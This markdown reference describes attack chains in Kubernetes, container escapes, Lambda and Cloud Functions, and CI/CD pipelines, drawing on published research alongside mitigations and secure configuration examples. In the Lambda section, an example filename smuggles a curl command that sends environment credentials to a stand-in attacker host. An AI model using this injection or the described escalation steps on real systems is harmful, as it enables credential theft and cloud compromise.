# Container, Serverless, and CI/CD Attack Chains

## Table of Contents
1. [Kubernetes (EKS/AKS/GKE) Escalation](#kubernetes)
2. [Container Escape Techniques](#container-escape)
3. [Serverless Abuse (Lambda/Functions)](#serverless)
4. [CI/CD Pipeline Exploitation](#cicd)

---

## Kubernetes (EKS/AKS/GKE) Escalation

### Pod-to-Cloud Escalation — Four Stages
1. **Pod compromise** — App vulnerability, SSRF, RCE, deserialization
2. **Container escape** — Privileged pod, hostPID, hostPath, kernel exploit
3. **Node access** — Read node filesystem, access kubelet, steal credentials
4. **Cloud plane** — IMDS credentials (AWS), MI token (Azure), or workload identity

### Bishop Fox "Bad Pods" — 8 Configuration Levels
From most to least dangerous pod configurations:
1. `privileged: true` + `hostPID` + `hostNetwork` + `hostPath: /` → full node control
2. `privileged: true` only → escape via device access
3. `hostPID` → process injection, credential theft from other containers
4. `hostNetwork` → sniff traffic, access metadata service, attack node services
5. `hostPath: /` → read/write node filesystem (kubelet creds, other pod secrets)
6. `hostPath: /var/run/docker.sock` → Docker socket → create privileged containers
7. Only ServiceAccount token → K8s API abuse if RBAC is permissive
8. Zero special perms → kernel exploits still possible (CVE-based)

**Preconditions for Bad Pods exploitation:**
- **Requires:** Ability to deploy pods to the cluster (direct `kubectl` access, CI/CD pipeline, or compromised workload controller).
- **Blocked if:** (1) PSA `enforce: restricted` on the namespace — blocks levels 1-6. (2) PSA `enforce: baseline` — blocks levels 1-4. (3) OPA/Gatekeeper/Kyverno policies restricting pod security contexts. (4) GKE Autopilot — enforces restricted by default.
- **Assumptions:** No PSA enforcement, no OPA/Gatekeeper, standard (non-Autopilot) cluster.

### Pod Security Admission (PSA) — Replaces PodSecurityPolicy

K8s 1.25+ removed PodSecurityPolicy. Pod Security Admission (PSA) is the replacement:
- **enforce**: Rejects pods violating the policy
- **audit**: Allows but logs violations
- **warn**: Allows but warns user

**What to check:**
- Namespace labeled with `pod-security.kubernetes.io/enforce`? If not → no enforcement.
- `enforce: restricted` blocks privileged, hostPID, hostNetwork, hostPath.
- GKE Autopilot enforces restricted by default. Standard GKE/EKS/AKS do NOT.
- No PSA labels = all Bad Pods configurations deploy without restriction.

### EKS-Specific Vectors

**EKS Access Entry Escalation (Wiz, 2025):** `eks:CreateAccessEntry` + `eks:AssociateAccessPolicy` IAM permissions can grant `AmazonEKSClusterAdminPolicy` (equivalent to cluster-admin), enabling cloud-to-cluster lateral movement.

**EKS Pod Identity Credential Interception (Wiz, June 2025):** Pod Identity Agent exchanges JWT tokens for IAM credentials over **unencrypted HTTP**. Containers with `hostNetwork: true` can sniff these credentials for other pods on the same node.

**aws-auth ConfigMap:** Maps IAM roles/users to Kubernetes RBAC groups. Misconfigured entries can grant cluster-admin to unintended principals. `system:masters` group grants irrevocable admin access.

### AKS-Specific Vectors

**cloud-node-manager DaemonSet:** Overpermissive RBAC for this system component can be exploited for node-level privilege escalation.

**AKS Managed Identity:** AKS cluster's managed identity often has broad subscription permissions. Compromise node → steal MI token → Azure resource access.

### K8s RBAC Escalation (Unit 42)
Dangerous RBAC permissions enabling escalation:
- `create` on `pods` → run privileged pod
- `create` on `pods/exec` → exec into existing privileged pods
- `get` on `secrets` → read all namespace secrets including SA tokens
- `bind`/`escalate` verbs on `clusterroles` → create admin bindings
- `impersonate` verb → act as any user/service account

### IngressNightmare (CVE-2025-1974, CVSS 9.8)
Discovered by Wiz. Unauthenticated RCE in Ingress NGINX Controller affecting **48% of cloud environments**. Grants access to all secrets across all K8s namespaces. Critical for any EKS/AKS environment using ingress-nginx.

---

## Container Escape Techniques

### ECScape — ECS Cross-Task Credential Theft (Black Hat 2025)
Sweet Security research demonstrating critical ECS attack:
1. Compromised container queries IMDS for EC2 instance role credentials
2. Discovers Amazon ECS Agent endpoint via `ecs:DiscoverPollEndpoint`
3. Impersonates ECS agent via WebSocket connection
4. Obtains IAM credentials for **ANY other task** on the same EC2 host
5. CloudTrail attributes stolen API calls to the victim task's role (attribution evasion)

**Mitigation:** Use Fargate (microVM isolation) or explicitly disable IMDS access for tasks.

### AWS Log4Shell Hot Patch Escape (Unit42, CVE-2021-3100/3101)
AWS's own hot patch for Log4Shell introduced container escape vulnerability. The patching service ran with elevated privileges and could be exploited to break out of any container runtime.

### General Container Escape Vectors
- Privileged containers → `/dev` device access → host filesystem
- Docker socket mount → create privileged container → escape
- `hostPID` namespace → `/proc/<host-pid>/root` → host filesystem
- Kernel exploits (CVE-2022-0185, CVE-2024-1086) → namespace escape
- OverlayFS exploits → break container filesystem isolation
- `CAP_SYS_ADMIN` + user namespace → mount host filesystems

### GKE-Specific Vectors

**Node SA → Cloud Escalation:** Default GKE node SA often has broad permissions (Editor in legacy
configs). Compromise pod → if privileged or hostNetwork → access node IMDS at
`metadata.google.internal` → steal node SA token → cloud-level operations.

**Workload Identity Bypass:** GKE Workload Identity maps K8s SAs to GCP SAs. If node pool doesn't
have Workload Identity enabled, pods fall back to node SA (often overpermissioned). Attacker
compromises any pod → gets the node-level SA token instead of the intended pod-level one.

**GKE Metadata Concealment:** Without `--metadata=disable-legacy-endpoints=true` and Workload
Identity, any pod can access node SA token via IMDS. No GCP equivalent of AWS IMDSv2 session tokens.

**cloud-node-manager DaemonSet (AKS/GKE):** Overpermissive RBAC for system DaemonSets can be
exploited for node-level privilege escalation.

### Cloud Run Exploitation

**SA Token from Metadata:** Cloud Run instances expose SA tokens via metadata server. The endpoint
differs from Compute Engine: `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`
with required header `Metadata-Flavor: Google`. Any SSRF or code injection → SA token theft.

**Network Stack Nuance (VPC Connector Impact):**
- **Without VPC Connector:** Cloud Run has direct internet egress but NO access to VPC-internal
  resources. Metadata server is always reachable. SSRF can hit internet targets + metadata only.
- **With VPC Connector (all-traffic routing):** Cloud Run traffic routes through VPC. SSRF can reach
  VPC-internal resources (databases, internal APIs, other services). Metadata still reachable.
  This dramatically expands SSRF blast radius — attacker can pivot to private network resources.
- **With VPC Connector (private-ranges-only):** Only RFC1918 traffic goes through VPC. Internet
  egress bypasses connector. Metadata reachable. SSRF can hit private network + metadata.
- **Direct VPC Egress (2024+):** No connector needed — Cloud Run directly in VPC subnet. Full
  VPC network access. Metadata reachable. Broadest SSRF attack surface.

**Key difference from Lambda:** AWS Lambda in VPC loses internet access unless NAT Gateway configured.
GCP Cloud Run always has both internet AND metadata access regardless of VPC configuration.
This makes Cloud Run SSRF universally dangerous — there is no "isolated" configuration.

**Public Cloud Run with Auth Bypass:** Services set to `--allow-unauthenticated` + overpermissioned
SA → any internet user triggers the function → SA token accessible from within.

**Container Image Poisoning:** Attacker with Artifact Registry write access pushes backdoored image
→ Cloud Run pulls on next deploy → code executes with service's SA. ImageRunner vulnerability
(Tenable, Jan 2025) showed this could work even without explicit AR permissions.

### GCP Cloud Functions Exploitation

**Function Admin → Project Takeover (R3d Buck3T, 2025):** `cloudfunctions.functions.update` or
`cloudfunctions.functions.create` + `iam.serviceAccounts.actAs` → rebind function to a SA with
Owner → deploy token-stealing code → full project takeover.

**Cloud Build Confused Deputy (Tenable TRA-2024-20, 2024):** Cloud Function deployment triggers Cloud Build
→ Cloud Build default SA token exfiltrated via malicious dependency in function code. Google
mitigated by allowing custom SA for Cloud Build in function deployments.

**Event Injection:** Cloud Functions triggered by GCS events, Pub/Sub, or HTTP are vulnerable to
input injection if event data reaches shell execution or deserialization without sanitization.

---

## Serverless Abuse (Lambda/Azure Functions)

### Lambda Privilege Escalation — Three Vectors

**Vector 1: Code Injection** — `lambda:UpdateFunctionCode` on existing function with overpermissioned role → replace code → execute as that role. Real-world: attackers achieved admin in under 10 minutes (Sysdig, Nov 2025).

**Vector 2: Function Creation** — `lambda:CreateFunction` + `iam:PassRole` → create new function with admin role → invoke for arbitrary API calls.

**Vector 3: Layer Poisoning** — `lambda:UpdateFunctionConfiguration` → add malicious Layer that persists across code updates. Layers modify the runtime environment (intercept calls, exfil creds). Backdoor survives function redeployment.

### Lambda Event Injection
Functions processing untrusted input (S3 events, API Gateway params, SQS messages) are vulnerable to injection:
- Filename: `Order.png;curl https://attacker.com?$(env|base64)` → extracts `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `AWS_SESSION_TOKEN`
- API parameter → command injection if input reaches shell execution
- Deserialization → RCE if function deserializes untrusted data

### Lambda Environment Variable Exposure
`lambda:GetFunction` or `lambda:GetFunctionConfiguration` returns environment variables including any hardcoded secrets, database connection strings, API keys stored there.

### Azure Functions Abuse
Similar patterns to Lambda:
- `Microsoft.Web/sites/publishxml/action` → get publish credentials → deploy arbitrary code
- Function App with MI → steal MI token from within function context
- Timer trigger functions → scheduled persistence mechanism
- HTTP trigger → always-on endpoint for C2 or data exfiltration

---

## CI/CD Pipeline Exploitation

### GitHub Actions OIDC Misconfiguration — The #1 CI/CD-to-Cloud Vector
Organizations configuring IAM trust policies checking only `aud` (audience) but not `sub` (subject) allow **any GitHub repository** to assume the target role.

**Vulnerable trust policy pattern:**
```json
{
  "Condition": {
    "StringEquals": {
      "token.actions.githubusercontent.com:aud": "sts.amazonaws.com"
    }
  }
}
```
Missing `sub` condition means ANY GitHub workflow in ANY repository can assume this role.

**Preconditions for OIDC exploitation:**
- **Requires:** Active OIDC provider trust in the target account. Attacker must generate a valid JWT from the trusted provider (e.g., any GitHub repo if only `aud` is checked).
- **Blocked if:** (1) `sub` claim validated with specific repo+branch. (2) RCP restricts resource access from federated principals. (3) SCP limits what the assumed role can do.
- **Assumptions:** OIDC trust exists with audience-only check. Attacker has access to generate JWTs from the provider.

**Secure pattern requires:**
```json
{
  "StringLike": {
    "token.actions.githubusercontent.com:sub": "repo:YOUR-ORG/YOUR-REPO:*"
  }
}
```

**Tool:** `oidc-scanner-aws` (Tinder Security Labs) for black-box assessment.

### Azure DevOps Exploitation

**CVE-2023-21553:** Pipeline takeover via logging command injection through commit messages. Attacker commits message containing Azure Pipelines logging commands → modifies pipeline variables → escalates permissions.

**CVE-2023-36561:** Zero-click vulnerability. Opening a PR from a fork triggers a pipeline that Azure confuses for an internal build → grants access to secrets and service connections.

**Credential Extraction (Reversec, 2025):** Techniques for extracting Service Connection credentials from pipeline agents, including SOCKS proxy establishment for Conditional Access bypass.

**Service Connections — The Crown Jewels:**
ADO Service Connections store credentials for Azure subscriptions, AWS accounts, GitHub, Docker
registries, K8s clusters, and more. Exploitation paths:
- `Endpoint Administrators` group → create/modify service connections → credential injection
- Pipeline with service connection access → extract credentials at runtime via `$(serviceConnection.token)`
- Service Connections using Contributor/Owner on Azure subscriptions → full cloud takeover from pipeline
- Workload Identity Federation connections (secretless) → check if subject constraints are loose

**Variable Groups & Secret Variables:**
- Variable groups linked to Azure Key Vault → pipeline access = Key Vault secret access
- Secret variables accessible to any pipeline in the project unless restricted
- `$(System.AccessToken)` → OAuth token with pipeline's identity → enumerate/modify ADO resources
- Library security: by default ALL pipelines can access ALL variable groups in a project

**Agent Pools — Self-Hosted Attack Surface:**
- Self-hosted agents run on customer infrastructure with persistent storage between jobs
- Agents retain workspace data (source code, secrets, build artifacts) across pipeline runs
- Compromise one agent → access all repos/secrets from all pipelines using that pool
- Agent registration token → register rogue agent → intercept pipeline jobs
- Default agent capabilities expose OS, tools, network access to pipelines

**YAML Pipeline Injection Patterns:**
- Fork-based injection: PR from fork triggers pipeline → if `pr:` trigger includes forks without
  `requireChangedPaths`, attacker code executes with pipeline permissions
- Template injection: `${{ }}` compile-time expressions can access pipeline variables before
  secret masking → leak secrets via carefully crafted template parameters
- Resource authorization bypass: `resources.pipelines` can reference other pipelines' outputs →
  if authorization is set to "permit all", any pipeline accesses any resource
- Conditional insertion: inject `condition: always()` into steps that should be conditional →
  force execution of gated stages

**ADO → Azure Cloud Lateral Movement:**
Service Connection with Azure subscription access → `az` CLI in pipeline → full ARM API access.
Chain: compromise pipeline → extract SC credentials → authenticate to Azure → enumerate/modify
cloud resources. If SC has Owner role → create new SPs, modify RBAC, deploy resources, access
Key Vault. This is the most common ADO-to-Azure attack path in enterprise environments.

### CodeBuild Supply Chain (Wiz, 2025-2026)
Misconfiguration in CodeBuild that could enable supply chain attacks via malicious pull requests injecting backdoors into AWS SDK builds. Described as potentially "bigger than SolarWinds." Fixed by AWS September 2025.

### General CI/CD Attack Patterns
- **Secret extraction:** Most CI/CD systems expose secrets as environment variables → command injection or debug output leaks them
- **Pipeline injection:** Modify pipeline YAML in source repo → runs with pipeline's service account
- **Artifact poisoning:** Inject into build outputs consumed by downstream services
- **Runner/agent compromise:** Self-hosted runners often have excessive permissions and poor isolation

### Supply Chain Attack Trends (2025-2026)
- `tj-actions/changed-files` GitHub Action compromise
- Nx build system attack (`s1ngularity`)
- Shai-Hulud npm campaigns (25,000+ malicious repos)
- Supply chain attacks account for >50% of Wiz's most-read investigations in 2025
